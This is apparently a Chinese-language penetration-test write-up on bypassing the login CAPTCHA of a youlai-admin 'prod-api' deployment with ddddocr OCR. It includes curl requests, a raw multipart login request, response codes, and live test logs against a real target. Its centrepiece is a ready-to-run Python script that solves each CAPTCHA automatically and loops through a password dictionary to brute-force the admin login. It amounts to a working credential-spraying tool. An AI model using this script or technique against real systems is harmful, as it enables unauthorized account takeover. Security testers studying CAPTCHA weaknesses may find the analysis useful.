# youlai-admin（/prod-api）登录图形验证码 OCR 穿透

## 0. 前置条件

- 能直连目标 443（本机直达即可，无需代理）。
- 本机 `pip install requests ddddocr`（实测环境 python313 已可 import ddddocr）。
- 目标为 youlai-boot 前端模板：接口前缀 `/prod-api`，登录 `/prod-api/api/v1/auth/login`，
  响应统一 `{"code":"00000","data":...,"msg":...}` 结构。

## 1. 取图（匿名、无凭据）

```bash
curl -sk 'https://TARGET/prod-api/api/v1/auth/captcha'
```

响应样例：

```json
{"code":"00000","msg":"操作成功",
 "data":{"captchaKey":"2929",
         "captchaBase64":"data:image/png;base64,iVBORw0KG..."}}
```

- `captchaKey` 每次请求都变化（实测连续四次：8930 / 1581 / 2929 / 8222）。
- 该端点匿名可取、实测未观察到频控。

## 2. OCR

去掉 `data:image/png;base64,` 前缀后 base64 解码落成 cap.png，再：

```bash
python -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))"
# 例：bnav
```

图码是 **4 位小写字母**，ddddocr 默认模型即可稳定识别，无需放大、二值化等预处理。

## 3. 提交登录（multipart/form-data）

```
POST /prod-api/api/v1/auth/login HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="username"

admin
------X
Content-Disposition: form-data; name="password"

123456
------X
Content-Disposition: form-data; name="captchaKey"

2929
------X
Content-Disposition: form-data; name="captchaCode"

bnav
------X
Content-Disposition: form-data; name="rememberMe"

false
------X--
```

响应判读：

| code | msg | 含义 |
|---|---|---|
| 00000 | 操作成功 | 登录成功，data 内含 token |
| **00003** | 登录失败 | **验证码通过**，进入口令比对 → 图码已穿透 |
| 00001 | 验证码错误 | 图码未过（OCR 错 / key 过期 / key 复用） |

## 4. 对照组（必做，用于排除"图码从不校验"）

取一张新图（新的 captchaKey）后，`captchaCode` 故意填 `0000`：

```
→ HTTP 200, 40 字节, {"code":"00001","msg":"验证码错误"}
```

与上一步 00003 的差异即证明服务端真在图码校验，00003 可作为"验证码已过"的可信判据。

## 5. 可复现脚本

```python
# youlai_prodapi_captcha_ocr_probe.py
# pip install requests ddddocr
import argparse, base64, hashlib, sys, time
import requests, urllib3, ddddocr

urllib3.disable_warnings()
BASE    = "https://TARGET"                      # 改成目标根，如 https://177.4.34.52
CAPTCHA = BASE + "/prod-api/api/v1/auth/captcha"
LOGIN   = BASE + "/prod-api/api/v1/auth/login"

OCR = ddddocr.DdddOcr(show_ad=False)

def get_captcha(s):
    r = s.get(CAPTCHA, verify=False, timeout=15)
    r.raise_for_status()
    d = r.json()["data"]
    key = str(d["captchaKey"])
    b64 = d["captchaBase64"].split(",", 1)[-1]      # 去掉 data:image/png;base64,
    return key, base64.b64decode(b64)

def try_login(s, user, pwd):
    key, png = get_captcha(s)
    code = OCR.classification(png)
    # 必须 multipart/form-data
    files = {
        "username":   (None, user),
        "password":   (None, pwd),
        "captchaKey": (None, key),
        "captchaCode": (None, code),
        "rememberMe": (None, "false"),
    }
    r = s.post(LOGIN, files=files, verify=False, timeout=15)
    body = r.text
    tag = hashlib.sha1(body.encode()).hexdigest()[:12].upper()
    print("[*] captchaKey=%s ocr=%s -> %s %dB SHA1:%s %s"
          % (key, code, r.status_code, len(body), tag, body[:120]))
    return body

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass", dest="pwd", default="123456")
    ap.add_argument("--dict", help="口令字典文件，每行一个")
    ap.add_argument("--rate", type=float, default=1.0, help="每次尝试间隔秒")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False                             # 避免走系统代理

    targets = [a.pwd] if not a.dict else [
        l.strip() for l in open(a.dict, encoding="utf-8", errors="ignore") if l.strip()
    ]
    for pwd in targets:
        body = try_login(s, a.user, pwd)
        if '"code":"00000"' in body.replace(" ", ""):
            print("[+] HIT %s : %s" % (a.user, pwd))
            print(body)
            sys.exit(0)
        time.sleep(a.rate)

if __name__ == "__main__":
    main()
```

## 6. 实测记录（判据成立性）

- 2026-11-05 09:57–09:59（UTC+8），Windows 执行机 `curl.exe --noproxy '*'` 直连。
- 第一次：key=2929，OCR→`bnav`，提交 admin/123456 → 200，37 字节，`{"code":"00003","msg":"登录失败"}`。
- 第二次独立复现：key=8222，OCR→`ttwr`，提交 admin/Admin@123 → 200，37 字节，
  SHA1 `1E69E2F6589F`，同样 `{"code":"00003","msg":"登录失败"}`。
- 对照组：key=1581，captchaCode=0000 → 200，40 字节，SHA1 `416369AF4651`，
  `{"code":"00001","msg":"验证码错误"}`。
- 两次 OCR 结果均被服务端接受 ⇒ 图码防护对自动化无效。

## 7. 影响与边界

- 图码是登录链路上唯一的自动化门槛，穿透后即为标准的在线口令喷洒/撞库面；
  账号锁定策略、IP 频控、口令加密等要单独再看（本目标这两次测试中未观察到验证码侧频控）。
- 本结论只覆盖"验证码可自动化"这一层，不代表已获得有效口令；命中后仍需正常登录
  取得 token 才能继续。
- 若后续版本换成行为验证码（滑块/点选）或加 WAF 风控，本条失效。